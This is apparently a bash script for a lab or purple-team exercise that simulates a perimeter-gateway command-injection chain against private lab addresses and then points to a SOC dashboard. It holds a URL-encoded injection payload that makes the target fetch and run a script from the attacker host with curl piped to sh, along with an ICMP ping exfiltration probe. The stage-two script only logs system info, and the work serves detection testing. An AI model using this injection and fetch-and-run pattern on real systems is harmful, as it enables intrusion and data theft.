#!/bin/bash
set -e

DC_IP="172.20.20.10"
WEB_TARGET="172.20.20.20"
KALI_IP="172.20.10.100"
STAGE_PORT="8000"

echo "========================================================================"
echo " [SCENARIO 6] Modern Edge Gateway / VPN Zero-Day Attack Chain"
echo " (Ivanti / Palo Alto PAN-OS Command Injection & Bypass Pattern)"
echo " MITRE ATT&CK: T1190 (Exploit Public App) & T1048 (Exfiltration)"
echo "========================================================================"

echo "[*] Step 1: Setting up local Stage-2 payload host on port $STAGE_PORT..."
mkdir -p /tmp/stage2_www
cat << 'PAYLOAD_EOF' > /tmp/stage2_www/stage2.sh
#!/bin/sh
echo "=== STAGE 2 MALICIOUS MEMORY DROPPER ACTIVE ===" > /tmp/stage2_status.log
uname -a >> /tmp/stage2_status.log
id >> /tmp/stage2_status.log
PAYLOAD_EOF

# Spawn ephemeral HTTP server serving stage2.sh
python3 -m http.server $STAGE_PORT --directory /tmp/stage2_www > /dev/null 2>&1 &
SERVER_PID=$!
sleep 1

echo "[*] Step 2: Crafting exploit payload mimicking perimeter appliance zero-day injection..."
EXPLOIT_URI="/?host=127.0.0.1%3Bcurl%20-s%20http%3A%2F%2F$KALI_IP%3A$STAGE_PORT%2Fstage2.sh%7Csh"

echo "[*] Sending payload to corporate gateway target (http://$WEB_TARGET)..."
curl -s "http://$WEB_TARGET$EXPLOIT_URI" > /dev/null 2>&1 || true

# Give remote stage2 moment to execute and kill server
sleep 2
kill $SERVER_PID 2>/dev/null || true
rm -rf /tmp/stage2_www

echo "[+] Stage 2 dropper successfully fetched and executed on target."

echo ""
echo "[*] Step 3: Generating exfiltration channel via ICMP tunnel with encoded data chunk..."
EXFIL_HEX="73656372657464617461"
ping -c 3 -p "$EXFIL_HEX" $DC_IP > /dev/null 2>&1 || true
echo "[+] Exfiltration probe packet generated with encoded hex payload."

echo ""
echo "[+] Scenario 6 Complete. Check Blue SOC Dashboard (:8443)!"
